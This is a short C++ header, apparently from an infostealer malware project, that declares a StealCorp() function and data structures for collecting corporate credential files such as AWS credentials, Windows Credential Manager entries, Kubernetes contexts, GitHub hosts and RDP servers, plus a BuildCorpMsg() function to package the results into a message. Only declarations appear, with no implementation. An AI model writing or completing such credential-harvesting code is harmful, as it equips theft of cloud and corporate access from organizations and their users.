#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct CorpFile {
    std::string rel;  // "Corp/Cloud/AWS_credentials"
    std::vector<uint8_t> data;
};

struct CorpOut {
    bool found = false;
    long nfiles = 0;
    long ncreds = 0;    // entradas Windows Credential Manager
    long naccounts = 0; // labels (aws profiles, kube contexts, gh hosts, rdp servers...)
    std::vector<std::string> accounts;  // preview SIN secretos
    std::vector<CorpFile> files;
    std::string summary;
};

CorpOut StealCorp();
std::string BuildCorpMsg(const CorpOut& c);
